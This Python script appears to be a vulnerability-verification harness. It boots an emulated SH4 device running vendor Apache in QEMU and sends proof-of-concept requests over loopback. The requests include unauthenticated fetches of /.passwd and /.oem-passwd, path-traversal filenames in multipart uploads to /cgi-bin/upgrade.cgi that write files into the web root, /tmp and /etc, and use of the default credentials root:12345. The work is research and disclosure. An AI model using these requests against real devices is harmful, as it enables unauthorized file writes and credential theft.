#!/usr/bin/env python3
"""Boot the B04-18 SH4 guest once and drive the PoC requests against the vendor Apache + upgrade.cgi.

Usage: run_vm.py <work_dir>/emu     (after build_guest.sh)
Saves under <work>/emu/out/: qemu.command, curl.command, one raw response per request (status line,
headers and body exactly as received), result.json, console.log, fs-evidence.txt.
Only the loopback port assigned here is contacted; QEMU is always terminated at the end.
"""
import datetime, hashlib, json, os, pathlib, shlex, signal, socket, subprocess as sp, sys, time

G = pathlib.Path(sys.argv[1]).resolve()
O = G / 'out'
O.mkdir(parents=True, exist_ok=True)
MARK_READY = b'===== HTTP READY CHECK ====='
MARK_END = b'===== FS EVIDENCE END ====='


def now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat()


def interrupted(signum, frame):
    raise SystemExit(128 + signum)


for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
    signal.signal(sig, interrupted)

with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    port = s.getsockname()[1]

cmd = ['qemu-system-sh4', '-name', 'B04-18-SH4-poc', '-machine', 'r2d', '-m', '64M', '-accel', 'tcg',
       '-no-reboot', '-display', 'none', '-monitor', 'none', '-serial', 'file:' + str(O / 'scif0.log'),
       '-serial', 'file:' + str(O / 'console.log'), '-kernel', str(G / 'kernel/zImage'),
       '-initrd', str(G / 'guest-poc.cpio.gz'), '-append',
       'console=ttySC1,115200 noiotrap rootfstype=ramfs rdinit=/init panic=-1 loglevel=7',
       '-netdev', f'user,id=lan,restrict=on,ipv6=off,net=10.10.70.0/24,host=10.10.70.2,'
                  f'hostfwd=tcp:127.0.0.1:{port}-10.10.70.48:80',
       '-device', 'rtl8139,netdev=lan,addr=02,mac=52:54:00:04:18:02']
(O / 'qemu.command').write_text(shlex.join(cmd) + '\n')

B = '----B04-18-PoC-Boundary-7f3a9c'
MARK = 'B04-18-PoC-' + hashlib.sha256(bytes([int(time.time()) & 0xff])).hexdigest()[:12]


def multipart(filename, data):
    body = (f'--{B}\r\nContent-Disposition: form-data; name="upgrade_file"; filename="{filename}"\r\n'
            f'Content-Type: application/octet-stream\r\n\r\n{data}\r\n--{B}--\r\n')
    return body.encode(), f'multipart/form-data; boundary={B}'


HDOC = '../../../usr/local/apache/htdocs/'   # /var/ftp/pub/../../../ = /
noauth_body, noauth_ct = multipart(HDOC + 'poc_b04_18_noauth.html', MARK + ' written WITHOUT credentials')
wrongpw_body, wrongpw_ct = multipart(HDOC + 'poc_b04_18_wrongpw.html', MARK + ' written with a wrong password')
trav_body, trav_ct = multipart(HDOC + 'poc_b04_18.html', MARK)
plain_body, plain_ct = multipart('poc_plain_3800D.tgz', MARK + ' benign upload, intended directory')
etc_body, etc_ct = multipart('../../../etc/poc_b04_18_root_owned', MARK + ' must NOT be created (root-owned dir)')
tmp_body, tmp_ct = multipart('../../../tmp/poc_b04_18_tmp.txt', MARK + ' written into world-writable /tmp via traversal')
for n, b in (('noauth', noauth_body), ('wrongpw', wrongpw_body), ('traversal', trav_body),
             ('plain', plain_body), ('etc', etc_body), ('tmp', tmp_body)):
    (O / f'body_{n}.multipart').write_bytes(b)

base = ['curl', '-q', '--noproxy', '*', '-i', '-sS', '--http1.1', '--raw', '--connect-timeout', '3',
        '--max-time', '10', '-H', 'Host: 192.168.0.1']
url = f'http://127.0.0.1:{port}'
requests = [
    ('01_get_passwd_noauth', 'GET /.passwd (no credentials)', base + [url + '/.passwd']),
    ('02_get_oem_passwd_noauth', 'GET /.oem-passwd (no credentials)', base + [url + '/.oem-passwd']),
    ('03_post_traversal_noauth', 'POST /cgi-bin/upgrade.cgi traversal filename, NO credentials',
     base + ['-X', 'POST', '-H', 'Content-Type: ' + noauth_ct, '--data-binary', '@' + str(O / 'body_noauth.multipart'),
             url + '/cgi-bin/upgrade.cgi']),
    ('04_post_traversal_wrongpw', 'POST /cgi-bin/upgrade.cgi traversal filename, root:wrong-password',
     base + ['-u', 'root:wrong-password', '-X', 'POST', '-H', 'Content-Type: ' + wrongpw_ct,
             '--data-binary', '@' + str(O / 'body_wrongpw.multipart'), url + '/cgi-bin/upgrade.cgi']),
    ('05_post_plain_auth', 'POST /cgi-bin/upgrade.cgi benign filename, root:12345 (control)',
     base + ['-u', 'root:12345', '-X', 'POST', '-H', 'Content-Type: ' + plain_ct,
             '--data-binary', '@' + str(O / 'body_plain.multipart'), url + '/cgi-bin/upgrade.cgi']),
    ('06_post_traversal_auth', 'POST /cgi-bin/upgrade.cgi filename=../../../usr/local/apache/htdocs/poc_b04_18.html, root:12345',
     base + ['-u', 'root:12345', '-X', 'POST', '-H', 'Content-Type: ' + trav_ct,
             '--data-binary', '@' + str(O / 'body_traversal.multipart'), url + '/cgi-bin/upgrade.cgi']),
    ('07_get_written_file', 'GET /poc_b04_18.html (no credentials; file written by request 06)',
     base + [url + '/poc_b04_18.html']),
    ('09_post_tmp_auth', 'POST /cgi-bin/upgrade.cgi filename=../../../tmp/poc_b04_18_tmp.txt, root:12345 (traversal, world-writable dir)',
     base + ['-u', 'root:12345', '-X', 'POST', '-H', 'Content-Type: ' + tmp_ct,
             '--data-binary', '@' + str(O / 'body_tmp.multipart'), url + '/cgi-bin/upgrade.cgi']),
    ('08_post_etc_auth', 'POST /cgi-bin/upgrade.cgi filename=../../../etc/poc_b04_18_root_owned, root:12345 (boundary test)',
     base + ['-u', 'root:12345', '-X', 'POST', '-H', 'Content-Type: ' + etc_ct,
             '--data-binary', '@' + str(O / 'body_etc.multipart'), url + '/cgi-bin/upgrade.cgi']),
]

info = dict(arch='sh4', boot='qemu-system-sh4 -M r2d, TuxBoot zImage (Linux 5.15) + initramfs with vendor Apache 1.3.39',
            host_port=port, marker=MARK, probes=[], start=now())


def dump():
    (O / 'result.json').write_text(json.dumps(info, indent=2, ensure_ascii=False) + '\n')


def console():
    p = O / 'console.log'
    return p.read_bytes() if p.exists() else b''


with (O / 'qemu.log').open('wb') as log, (O / 'curl.command').open('w') as cmds, (O / 'curl.stderr').open('wb') as cerr:
    vm = sp.Popen(cmd, stdin=sp.DEVNULL, stdout=log, stderr=sp.STDOUT)
    info['qemu_pid'] = vm.pid
    dump()
    try:
        deadline = time.monotonic() + 150
        ready = False
        while vm.poll() is None and time.monotonic() < deadline:
            if MARK_READY in console():
                ready = True
                break
            if b'Kernel panic' in console():
                break
            time.sleep(0.25)
        info['http_ready'] = ready
        info['ready_at'] = now()
        dump()
        if ready:
            for name, desc, args in requests:
                print(shlex.join(args), file=cmds, flush=True)
                t0 = time.monotonic()
                res = sp.run(args, capture_output=True, timeout=20)
                (O / (name + '.raw')).write_bytes(res.stdout)
                cerr.write(res.stderr)
                cerr.flush()
                head, sep, body = res.stdout.partition(b'\r\n\r\n')
                rec = dict(request=desc, file=name + '.raw', curl_exit=res.returncode,
                           status=head.partition(b'\r\n')[0].decode('latin1'),
                           server=(next((l.decode('latin1') for l in head.split(b'\r\n') if l.lower().startswith(b'server:')), '')),
                           www_authenticate=(next((l.decode('latin1') for l in head.split(b'\r\n') if l.lower().startswith(b'www-authenticate:')), '')),
                           content_type=(next((l.decode('latin1') for l in head.split(b'\r\n') if l.lower().startswith(b'content-type:')), '')),
                           response_bytes=len(res.stdout), body_bytes=len(body),
                           body_sha256=hashlib.sha256(body).hexdigest(),
                           body_is_mark=body.strip() == MARK.encode(),
                           body_head=body[:120].decode('latin1').replace('\r', '\\r').replace('\n', '\\n'))
                info['probes'].append(rec)
                dump()
                print('%-28s curl=%d %s' % (name, res.returncode, rec['status']))
        if ready:
            # standalone PoC from the report (poc/poc_web.py) against the same guest
            poc = pathlib.Path(__file__).resolve().parent.parent / 'poc_web.py'
            if poc.exists():
                res = sp.run([sys.executable, '-I', str(poc), url, '--user', 'root', '--password', '12345'],
                             capture_output=True, timeout=120, env=dict(os.environ, PYTHONDONTWRITEBYTECODE='1'))
                (O / 'poc_web.log').write_bytes(b'$ python3 -I poc/poc_web.py %s --user root --password 12345\n' % url.encode()
                                                + res.stdout + res.stderr + b'[exit code %d]\n' % res.returncode)
                info['poc_web_exit'] = res.returncode
                print(res.stdout.decode('latin1'), end='')
        # let the guest print its file-system evidence and power off
        deadline = time.monotonic() + 150
        while vm.poll() is None and time.monotonic() < deadline:
            if MARK_END in console():
                time.sleep(3)
                break
            time.sleep(0.5)
    finally:
        if vm.poll() is None:
            info['terminated_by_runner'] = True
            vm.terminate()
            try:
                vm.wait(timeout=5)
            except sp.TimeoutExpired:
                vm.kill(); vm.wait()
        info['qemu_exit'] = vm.returncode
        info['end'] = now()
        data = console()
        info['guest_done'] = b'reboot: Power down' in data or b'reboot: System halted' in data
        section = data.partition(b'===== FS EVIDENCE START =====')[2].partition(b'===== FS EVIDENCE END =====')[0]
        (O / 'fs-evidence.txt').write_bytes(section.replace(b'\r\n', b'\n'))
        dump()
left = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout
(O / 'pgrep-after.txt').write_text(''.join(l + '\n' for l in left.splitlines() if 'B04-18' in l) or 'no B04-18 qemu-system process\n')
print(json.dumps({k: v for k, v in info.items() if k != 'probes'}, indent=1))
for r in info['probes']:
    print('%-28s %s | %s | %s | %d bytes' % (r['file'], r['status'], r['www_authenticate'], r['content_type'], r['body_bytes']))
